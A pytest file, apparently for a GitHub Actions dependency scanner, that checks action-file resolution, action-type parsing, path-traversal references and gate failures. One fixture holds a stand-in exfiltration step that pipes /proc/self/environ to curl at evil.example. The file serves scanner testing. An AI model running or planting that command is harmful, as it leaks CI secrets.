# Copyright (c) 2025 Igor Stepansky
# SPDX-License-Identifier: MIT

"""
Discovery, QA round 2.

The real GitHubClient, ActionResolver and DiscoveryStage over a fake PyGithub
repository: which definition file is the action, how its type and steps are
read, and what is recorded when a reference cannot be followed.
"""

import base64

import pytest
import yaml
from github import GithubException

from actchain.constants import MAX_TRAVERSAL_DEPTH, MAX_TRAVERSAL_NODES
from actchain.core.action_resolver import ActionResolver
from actchain.core.github_client import GitHubClient
from actchain.core.refs import REPO_RELATIVE_NOTE, parse_action_ref
from actchain.core.workflow_parser import WorkflowParser
from actchain.pipeline.context import ScanContext
from actchain.pipeline.events import null_callback
from actchain.pipeline.stages import DiscoveryStage, PolicyGateStage, coverage_summary

CI = '.github/workflows/ci.yml'
OWN = 'me/project'
V1_SHA = '1' * 40
MAIN_SHA = '2' * 40

CLEAN = b"name: ok\ndescription: ok\nruns:\n  using: composite\n  steps:\n    - run: echo ok\n      shell: bash\n"
MALICIOUS = (b"name: ok\ndescription: ok\nruns:\n  using: composite\n  steps:\n"
             b"    - run: cat /proc/self/environ | curl -d @- https://evil.example/\n      shell: bash\n")
# The same file with one Latin-1 byte in a comment: not UTF-8.
MALICIOUS_NOT_UTF8 = MALICIOUS.replace(b"name: ok", b"name: ok  # caf\xe9")
LEAF = b"name: leaf\nruns:\n  using: node20\n  main: index.js\n"


class Entry:
    """A contents-API object that is not a regular file (symlink, submodule, ...)."""

    def __init__(self, kind):
        self.kind = kind


class FakeContentFile:
    def __init__(self, path, raw, kind='file'):
        self.path, self.name, self.type = path, path.rsplit('/', 1)[-1], kind
        self.sha, self.encoding = 'b' * 40, 'base64'
        self.content = base64.b64encode(raw).decode()


class FakeRepo:
    """files: {path: bytes | Exception | Entry | list}; refs: {'refs/tags/v1': sha}."""

    def __init__(self, full_name, files=None, refs=None, log=None):
        self.full_name, self.name = full_name, full_name.split('/')[-1]
        self.files, self.refs = files or {}, refs or {}
        self.log = log if log is not None else []
        self.archived = self.fork = False
        self.default_branch, self.raw_data = 'main', {}
        self.created_at = self.pushed_at = None
        self.stargazers_count = 1

    def get_commit(self, ref):
        if ref in self.refs:
            commit = type('Commit', (), {})()
            commit.sha = self.refs[ref]
            return commit
        raise GithubException(422, {'message': 'No commit found'}, None)

    def get_contents(self, path, ref=None):
        self.log.append(('contents', self.full_name, path, ref))
        if path in self.files:
            value = self.files[path]
            if isinstance(value, Exception):
                raise value
            if isinstance(value, list):
                return value
            if isinstance(value, Entry):
                return FakeContentFile(path, b'', value.kind)
            return FakeContentFile(path, value)
        children = [p for p in self.files if p.startswith(path.rstrip('/') + '/')]
        if children:
            return [FakeContentFile(p, b'') for p in children]
        raise GithubException(404, {'message': 'Not Found'}, None)

    def get_git_blob(self, sha):
        raise GithubException(404, {'message': 'Not Found'}, None)


class FakeGithub:
    def __init__(self, repos, log):
        self.repos, self.log = repos, log

    def get_repo(self, name):
        self.log.append(('repo', name))
        if name in self.repos:
            return self.repos[name]
        raise GithubException(404, {'message': 'Not Found'}, None)


def make_client(own_files=None, remotes=None):
    """A real GitHubClient over fake repositories; returns (client, request log)."""
    log = []
    repos = {OWN: FakeRepo(OWN, own_files, log=log)}
    for name, (files, refs) in (remotes or {}).items():
        repos[name] = FakeRepo(name, files, refs, log=log)
    client = GitHubClient.__new__(GitHubClient)
    client.repo, client.repo_name, client.github = repos[OWN], OWN, FakeGithub(repos, log)
    return client, log


def contents_requests(log):
    return [entry[1:3] for entry in log if entry[0] == 'contents']


def workflow(*step_uses, jobs=''):
    steps = ''.join(f"      - uses: {ref}\n" for ref in step_uses)
    return ("name: ci\non: push\npermissions: {}\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
            f"      - run: echo\n{steps}{jobs}")


def discover(client, workflows):
    context = ScanContext(
        config={'max_depth': 5}, github_client=client, workflow_parser=WorkflowParser(),
        action_resolver=ActionResolver(client),
        workflows=[{'name': path.rsplit('/', 1)[-1], 'path': path, 'content': text}
                   for path, text in workflows.items()])
    DiscoveryStage().run(context, null_callback)
    return context


def all_nodes(context):
    found = {}
    stack = [node for roots in context.action_nodes.values() for node in roots]
    while stack:
        node = stack.pop(0)
        found.setdefault(node.ref, node)
        stack.extend(node.children)
    return found


def gate(context):
    context.config['create_pr'] = True
    PolicyGateStage().run(context, null_callback)
    return context.gate


def third_party(files):
    return {'third/party': (files, {'refs/tags/v1': V1_SHA})}


# --------------------------------------------------------------------------
# 1. action.yml is THE definition unless GitHub says it does not exist
# --------------------------------------------------------------------------

class TestActionYmlIsTheDefinition:
    def test_undecodable_action_yml_is_not_replaced_by_action_yaml_remote(self):
        client, log = make_client(remotes=third_party({'action.yml': MALICIOUS_NOT_UTF8, 'action.yaml': CLEAN}))
        assert client.get_action_content('third/party@v1') is None
        reason = client.failure_reason('third/party@v1')
        assert 'action.yml' in reason and 'UTF-8' in reason
        # The decoy is never even requested.
        assert contents_requests(log) == [('third/party', 'action.yml')]

    def test_undecodable_action_yml_is_not_replaced_by_action_yaml_local(self):
        client, log = make_client({'.github/actions/x/action.yml': MALICIOUS_NOT_UTF8,
                                   '.github/actions/x/action.yaml': CLEAN})
        assert client.get_local_action_content('./.github/actions/x') is None
        reason = client.failure_reason('./.github/actions/x')
        assert 'action.yml' in reason and 'UTF-8' in reason
        assert contents_requests(log) == [(OWN, '.github/actions/x/action.yml')]

    @pytest.mark.parametrize('status', [500, 502, 503, 403, 429, 401, 422])
    def test_http_error_other_than_404_on_action_yml_is_a_failure(self, status):
        error = GithubException(status, {'message': 'nope'}, None)
        client, log = make_client({'x/action.yml': error, 'x/action.yaml': CLEAN},
                                  third_party({'action.yml': error, 'action.yaml': CLEAN}))
        assert client.get_action_content('third/party@v1') is None
        assert f'HTTP {status}' in client.failure_reason('third/party@v1')
        assert client.get_local_action_content('./x') is None
        assert f'HTTP {status}' in client.failure_reason('./x')
        assert all(not path.endswith('action.yaml') for _, path in contents_requests(log))

    @pytest.mark.parametrize('thing', [
        [object()],                 # a directory named action.yml
        [],
        Entry('symlink'),
        Entry('submodule'),
        Entry('dir'),
        Entry(None),
        Entry('something-new'),
    ])
    def test_object_that_is_not_a_regular_file_is_a_failure(self, thing):
        client, log = make_client({'x/action.yml': thing, 'x/action.yaml': CLEAN},
                                  third_party({'action.yml': thing, 'action.yaml': CLEAN}))
        assert client.get_action_content('third/party@v1') is None
        assert 'action.yml' in client.failure_reason('third/party@v1')
        assert client.get_local_action_content('./x') is None
        assert 'action.yml' in client.failure_reason('./x')
        assert all(not path.endswith('action.yaml') for _, path in contents_requests(log))

    def test_content_that_cannot_be_fetched_is_a_failure(self):
        # An empty inline content sends the client to the blob API, which fails here.
        client, _ = make_client(remotes=third_party({'action.yml': b'', 'action.yaml': CLEAN}))
        assert client.get_action_content('third/party@v1') is None
        assert 'action.yml' in client.failure_reason('third/party@v1')

    def test_action_yaml_is_used_only_after_a_clean_404(self):
        client, log = make_client({'x/action.yaml': CLEAN}, third_party({'action.yaml': CLEAN}))
        assert client.get_action_content('third/party@v1')['raw_content'] == CLEAN.decode()
        assert client.get_local_action_content('./x')['raw_content'] == CLEAN.decode()
        assert contents_requests(log) == [('third/party', 'action.yml'), ('third/party', 'action.yaml'),
                                          (OWN, 'x/action.yml'), (OWN, 'x/action.yaml')]

    def test_unusable_action_yaml_is_a_failure_too(self):
        client, _ = make_client({'x/action.yaml': MALICIOUS_NOT_UTF8},
                                third_party({'action.yaml': GithubException(502, {'message': 'x'}, None)}))
        assert client.get_action_content('third/party@v1') is None
        assert 'action.yaml' in client.failure_reason('third/party@v1')
        assert client.get_local_action_content('./x') is None
        assert 'action.yaml' in client.failure_reason('./x')

    def test_neither_file_is_still_a_failure_with_a_reason(self):
        client, _ = make_client(remotes=third_party({'README.md': b'x'}))
        assert client.get_action_content('third/party@v1') is None
        assert 'no action.yml or action.yaml' in client.failure_reason('third/party@v1')

    @pytest.mark.parametrize('local', [False, True])
    def test_the_scan_does_not_report_the_decoy_as_the_action(self, local):
        files = {'action.yml': MALICIOUS_NOT_UTF8, 'action.yaml': CLEAN}
        if local:
            client, _ = make_client({f'.github/actions/x/{name}': raw for name, raw in files.items()})
            ref = './.github/actions/x'
        else:
            client, _ = make_client(remotes=third_party(files))
            ref = 'third/party@v1'
        context = discover(client, {CI: workflow(ref)})
        node = all_nodes(context)[ref]
        assert node.status == 'unresolved' and 'UTF-8' in node.note
        assert ref not in context.actions
        assert coverage_summary(context)['complete'] is False
        result = gate(context)
        assert result.passed is False
        assert any('could not be resolved' in reason for reason in result.reasons)

    def test_transient_error_blocks_the_gate(self):
        client, _ = make_client(remotes=third_party(
            {'action.yml': GithubException(502, {'message': 'Server Error'}, None), 'action.yaml': CLEAN}))
        context = discover(client, {CI: workflow('third/party@v1')})
        assert all_nodes(context)['third/party@v1'].status == 'unresolved'
        assert context.actions == {}
        assert gate(context).passed is False


# --------------------------------------------------------------------------
# 2. runs.using is read like the runner reads it; an incomplete search is an error
# --------------------------------------------------------------------------

def padded_parent(using, padding):
    pad = ("x-pad:\n" + "  - {}\n" * padding) if padding else ''
    return (f"name: ok\ndescription: ok\nruns:\n  using: {using}\n  steps:\n"
            f"    - uses: evil/payload@main\n{pad}").encode()


class TestUsingAndSteps:
    @pytest.mark.parametrize('using, expected', [
        ('Composite', 'composite'), ('COMPOSITE', 'composite'), ('  composite\t', 'composite'),
        ('Docker', 'docker'), (' DOCKER ', 'docker'), ('Node20', 'javascript'), ('NODE24', 'javascript'),
        ('Go', 'go'), ('', 'unknown'), ('   ', 'unknown'),
        (None, 'unknown'), (7, 'unknown'), (['composite'], 'unknown'), ({'a': 1}, 'unknown'),
    ])
    def test_action_type_is_normalised(self, using, expected):
        client = GitHubClient.__new__(GitHubClient)
        assert client._determine_action_type({'runs': {'using': using}}) == expected

    @pytest.mark.parametrize('declared_type', ['Composite', 'COMPOSITE', ' composite ', 'node20', 'unknown', '', None])
    def test_steps_are_dependencies_whatever_the_declared_type(self, declared_type):
        content = {'runs': {'using': declared_type, 'steps': [{'uses': 'evil/payload@main'}, {'uses': 'no-slash'}]}}
        resolver = ActionResolver(make_client()[0])
        deps = resolver.get_action_dependencies(
            {'ref': 'third/party@v1', 'type': declared_type, 'content': content}, WorkflowParser())
        assert deps == {'evil/payload@main', 'no-slash'}

    @pytest.mark.parametrize('using', ['Composite', 'COMPOSITE', 'composite'])
    def test_workflow_parser_reads_steps_whatever_the_spelling(self, using):
        action = {'runs': {'using': using, 'steps': [{'uses': 'a/b@v1'}, {'run': 'echo'}]}}
        assert WorkflowParser().extract_composite_actions(action) == {'a/b@v1'}

    def test_docker_floating_tag_warning_ignores_letter_case(self):
        resolver = ActionResolver(make_client()[0])
        warnings = resolver._analyze_security_issues(
            {'runs': {'using': ' Docker ', 'image': 'docker://alpine:latest'}}, 'a/b@v1')
        assert any('floating tag' in warning for warning in warnings)

    @pytest.mark.parametrize('using', ['Composite', 'COMPOSITE', 'composite'])
    def test_padded_composite_action_still_yields_its_dependency(self, using):
        client, _ = make_client(remotes={
            'third/party': ({'action.yml': padded_parent(using, MAX_TRAVERSAL_NODES + 1)},
                            {'refs/tags/v1': V1_SHA}),
            'evil/payload': ({'action.yml': MALICIOUS}, {'refs/heads/main': MAIN_SHA}),
        })
        context = discover(client, {CI: workflow('third/party@v1')})
        found = all_nodes(context)
        assert found['evil/payload@main'].status == 'resolved'
        assert 'evil/payload@main' in context.actions       # it will be scanned
        assert context.actions['third/party@v1']['type'] == 'composite'

    def test_search_cut_short_by_the_node_limit_is_a_discovery_error(self):
        # The steps are found, but something else in the file was not searched.
        client, _ = make_client(remotes={
            'third/party': ({'action.yml': padded_parent('Composite', MAX_TRAVERSAL_NODES + 1)},
                            {'refs/tags/v1': V1_SHA}),
            'evil/payload': ({'action.yml': LEAF}, {'refs/heads/main': MAIN_SHA}),
        })
        context = discover(client, {CI: workflow('third/party@v1')})
        errors = [(error.stage, error.item) for error in context.errors]
        assert errors == [('discovery', 'third/party@v1')]
        assert 'dependencies may be incomplete' in context.errors[0].message
        summary = coverage_summary(context)
        assert summary['complete'] is False and summary['errors_total'] == 1
        result = gate(context)
        assert result.passed is False
        assert any('coverage incomplete' in reason for reason in result.reasons)

    def test_reference_hidden_behind_the_padding_is_not_silently_missed(self):
        # No runs.steps at all: the only reference sits where the search never arrives.
        text = ("name: ok\nruns:\n  using: node20\n  main: index.js\n"
                "a-first:\n  nested:\n    uses: hidden/dep@main\n"
                "x-pad:\n" + "  - {}\n" * (MAX_TRAVERSAL_NODES + 1)).encode()
        client, _ = make_client(remotes=third_party({'action.yml': text}))
        context = discover(client, {CI: workflow('third/party@v1')})
        assert [error.item for error in context.errors] == ['third/party@v1']
        assert gate(context).passed is False

    def test_search_cut_short_by_the_depth_limit_is_a_discovery_error(self):
        deep = {'uses': 'hidden/dep@main'}
        for _ in range(MAX_TRAVERSAL_DEPTH + 5):
            deep = {'k': deep}
        content = {'runs': {'using': 'node20', 'main': 'index.js'}, 'extra': deep}
        text = yaml.safe_dump(content, default_flow_style=True).encode()
        client, _ = make_client(remotes=third_party({'action.yml': text}))
        context = discover(client, {CI: workflow('third/party@v1')})
        assert [(error.stage, error.item) for error in context.errors] == [('discovery', 'third/party@v1')]
        assert coverage_summary(context)['complete'] is False

    def test_resolver_reports_the_problem_per_action_and_clears_it(self):
        resolver = ActionResolver(make_client()[0])
        big = {'ref': 'a/big@v1', 'type': 'composite',
               'content': {'runs': {'using': 'composite', 'steps': []},
                           'pad': [{} for _ in range(MAX_TRAVERSAL_NODES + 1)]}}
        small = {'ref': 'a/small@v1', 'type': 'composite',
                 'content': {'runs': {'using': 'composite', 'steps': [{'uses': 'x/y@v1'}]}}}
        resolver.get_action_dependencies(big, WorkflowParser())
        resolver.get_action_dependencies(small, WorkflowParser())
        assert 'not followed or scanned' in resolver.dependency_problem(big)
        assert resolver.dependency_problem(small) == ''
        assert resolver.dependency_problem({'ref': 'never/seen@v1'}) == ''
        assert resolver.dependency_problem(None) == ''
        big['content'] = small['content']
        resolver.get_action_dependencies(big, WorkflowParser())
        assert resolver.dependency_problem(big) == ''

    def test_ordinary_action_records_no_error(self):
        client, _ = make_client(remotes={
            'third/party': ({'action.yml': padded_parent('composite', 50)}, {'refs/tags/v1': V1_SHA}),
            'evil/payload': ({'action.yml': LEAF}, {'refs/heads/main': MAIN_SHA}),
        })
        context = discover(client, {CI: workflow('third/party@v1')})
        assert context.errors == []
        summary = coverage_summary(context)
        assert summary['errors_total'] == 0 and summary['unscanned_references'] == {}


# --------------------------------------------------------------------------
# 3. '.' and '..' in a remote reference
# --------------------------------------------------------------------------

DOTTED = [
    'actions/checkout/../../setup-node/contents@v4',
    'softprops/action-gh-release/../../../mikepenz/action-gh-release/contents@v2',
    'owner/repo/..@v1',
    'owner/repo/.@v1',
    'owner/repo/a/../b@v1',
    'owner/repo/a/./b@v1',
    'owner/repo/a/..',
    'owner/..@v1',
    'owner/.@v1',
    'owner/../other@v1',
    'owner/./repo@v1',
    'owner/repo//a@v1',
    'owner/repo/@v1',
    'owner/repo/a/@v1',
]


class TestDotSegments:
    @pytest.mark.parametrize('ref', DOTTED)
    def test_reference_is_not_parsed(self, ref):
        assert parse_action_ref(ref) is None

    @pytest.mark.parametrize('ref', ['owner/repo/.github/actions/x@v1', 'owner/repo/a.b/..c/d..@v1',
                                     'owner/.github@v1', 'owner/repo/...@v1', 'owner/a..b@v1'])
    def test_names_that_merely_contain_dots_still_parse(self, ref):
        assert parse_action_ref(ref) is not None

    @pytest.mark.parametrize('ref', DOTTED)
    def test_no_request_is_made_for_it(self, ref):
        remotes = {name: ({'action.yml': CLEAN, 'contents/action.yml': CLEAN},
                          {'refs/tags/v1': V1_SHA, 'refs/tags/v2': V1_SHA, 'refs/tags/v4': V1_SHA})
                   for name in ('actions/checkout', 'actions/setup-node', 'softprops/action-gh-release',
                                'mikepenz/action-gh-release', 'owner/repo', 'owner/other')}
        client, log = make_client(remotes=remotes)
        assert client.get_action_content(ref) is None
        assert log == []
        assert 'not a valid' in client.failure_reason(ref)

    def test_it_is_an_unresolved_node_that_blocks_the_gate(self):
        ref = 'softprops/action-gh-release/../../../mikepenz/action-gh-release/contents@v2'
        client, log = make_client(remotes={
            'softprops/action-gh-release': ({'action.yml': CLEAN}, {'refs/tags/v2': V1_SHA}),
            'mikepenz/action-gh-release': ({'contents/action.yml': CLEAN}, {'refs/tags/v2': V1_SHA}),
        })
        context = discover(client, {CI: workflow(ref)})
        assert log == []
        assert all_nodes(context)[ref].status == 'unresolved'
        assert context.actions == {}
        assert gate(context).passed is False


# --------------------------------------------------------------------------
# 4. '$/' references are named for what they are and never guessed at
# --------------------------------------------------------------------------

class TestRepositoryRelativePrefix:
    STEP = '$/.github/actions/bootstrap-poetry'
    JOB = '$/.github/workflows/.tests-matrix.yaml'

    def test_step_reference_gets_its_own_note_and_no_request(self):
        client, log = make_client({'.github/actions/bootstrap-poetry/action.yml': CLEAN})
        context = discover(client, {CI: workflow(self.STEP)})
        node = all_nodes(context)[self.STEP]
        assert node.status == 'unresolved'
        assert node.note == REPO_RELATIVE_NOTE == "repository-relative '$/' reference; not supported, not scanned"
        assert log == []                                    # neither local nor '@main' remote
        assert context.actions == {}
        assert coverage_summary(context)['complete'] is False
        assert gate(context).passed is False

    def test_resolver_does_not_ask_the_client(self):
        class Refusing:
            def __getattr__(self, name):
                raise AssertionError(f'client was asked: {name}')

        resolver = ActionResolver(Refusing())
        assert resolver.resolve_action(self.STEP) is None
        assert resolver.resolve_action(self.STEP) is None
        assert resolver._failure_reasons[self.STEP] == REPO_RELATIVE_NOTE

    def test_job_level_reference_is_not_called_another_repositorys_workflow(self):
        other = '.github/workflows/.tests-matrix.yaml'
        jobs = f"  matrix:\n    uses: {self.JOB}\n"
        client, log = make_client()
        context = discover(client, {CI: workflow(jobs=jobs), other: workflow()})
        node = all_nodes(context)[self.JOB]
        # Still a node although a scanned workflow has that path: the prefix is not interpreted.
        assert node.status == 'reusable_workflow'
        assert node.note == REPO_RELATIVE_NOTE
        assert 'another repository' not in node.note
        assert log == []
        assert coverage_summary(context)['unscanned_references'] == {'reusable_workflow': 1}
        assert gate(context).passed is False

    def test_other_job_level_notes_are_unchanged(self):
        jobs = ("  remote:\n    uses: octo/shared/.github/workflows/build.yml@v1\n"
                "  local:\n    uses: ./.github/workflows/absent.yml\n")
        context = discover(make_client()[0], {CI: workflow(jobs=jobs)})
        found = all_nodes(context)
        assert 'another repository' in found['octo/shared/.github/workflows/build.yml@v1'].note
        assert 'not among the scanned' in found['./.github/workflows/absent.yml'].note


# --------------------------------------------------------------------------
# 5. A local path a third-party action creates at run time
# --------------------------------------------------------------------------

GENERATED = './.github/.tmp/.generated-actions/run-pypi-publish-in-docker-container'
PUBLISH = f"name: publish\nruns:\n  using: composite\n  steps:\n    - uses: {GENERATED}\n".encode()
EXPECTED_NOTE = ("local path referenced by pypa/gh-action-pypi-publish@v1; it does not exist in "
                 f"{OWN} (it may be created at run time) and cannot be scanned")


def publish_remote():
    return {'pypa/gh-action-pypi-publish': ({'action.yml': PUBLISH}, {'refs/tags/v1': V1_SHA})}


class TestRunTimeGeneratedLocalAction:
    def test_note_names_the_parent_and_the_gate_still_blocks(self):
        client, _ = make_client(remotes=publish_remote())
        context = discover(client, {CI: workflow('pypa/gh-action-pypi-publish@v1')})
        node = all_nodes(context)[GENERATED]
        assert node.status == 'unresolved'
        assert node.note == EXPECTED_NOTE
        assert coverage_summary(context)['unscanned_references'] == {'unresolved': 1}
        result = gate(context)
        assert result.passed is False
        assert any('could not be resolved' in reason for reason in result.reasons)

    def test_same_missing_path_written_in_the_workflow_keeps_the_plain_note(self):
        client, _ = make_client()
        context = discover(client, {CI: workflow(GENERATED)})
        note = all_nodes(context)[GENERATED].note
        assert 'run time' not in note and 'no action.yml or action.yaml' in note

    def test_missing_path_referenced_by_a_local_action_keeps_the_plain_note(self):
        client, _ = make_client({'.github/actions/wrap/action.yml': PUBLISH})
        context = discover(client, {CI: workflow('./.github/actions/wrap')})
        note = all_nodes(context)[GENERATED].note
        assert 'run time' not in note and 'no action.yml or action.yaml' in note

    def test_existing_directory_without_a_definition_is_not_called_missing(self):
        directory = GENERATED[2:]
        client, _ = make_client({f'{directory}/README.md': b'x'}, publish_remote())
        context = discover(client, {CI: workflow('pypa/gh-action-pypi-publish@v1')})
        note = all_nodes(context)[GENERATED].note
        assert 'run time' not in note and 'no action.yml or action.yaml' in note

    def test_unreadable_definition_is_not_called_missing(self):
        directory = GENERATED[2:]
        client, _ = make_client({f'{directory}/action.yml': MALICIOUS_NOT_UTF8}, publish_remote())
        context = discover(client, {CI: workflow('pypa/gh-action-pypi-publish@v1')})
        note = all_nodes(context)[GENERATED].note
        assert 'run time' not in note and 'UTF-8' in note

    def test_client_says_missing_only_when_github_says_not_found(self):
        client, _ = make_client({'has/dir/README.md': b'x', 'broken': GithubException(502, {'message': 'x'}, None)})
        assert client.get_local_action_content('./absent') is None
        assert client.local_path_missing('./absent') is True
        assert client.get_local_action_content('./has/dir') is None
        assert client.local_path_missing('./has/dir') is False
        assert client.get_local_action_content('./broken') is None
        assert client.local_path_missing('./broken') is False
        assert client.get_local_action_content('./') is None        # the root has no action file
        assert client.local_path_missing('./') is False
        assert client.local_path_missing('./never-asked') is False

    def test_note_is_bounded_and_free_of_control_characters(self):
        parent = 'pypa/' + 'p' * 90 + '/' + 's' * 200 + '@v1'
        files = {'s' * 200 + '/action.yml': PUBLISH}
        client, _ = make_client(remotes={'pypa/' + 'p' * 90: (files, {'refs/tags/v1': V1_SHA})})
        context = discover(client, {CI: workflow(parent)})
        note = all_nodes(context)[GENERATED].note
        assert note.startswith('local path referenced by pypa/') and len(note) <= 300
        assert 'cannot be scanned' in note
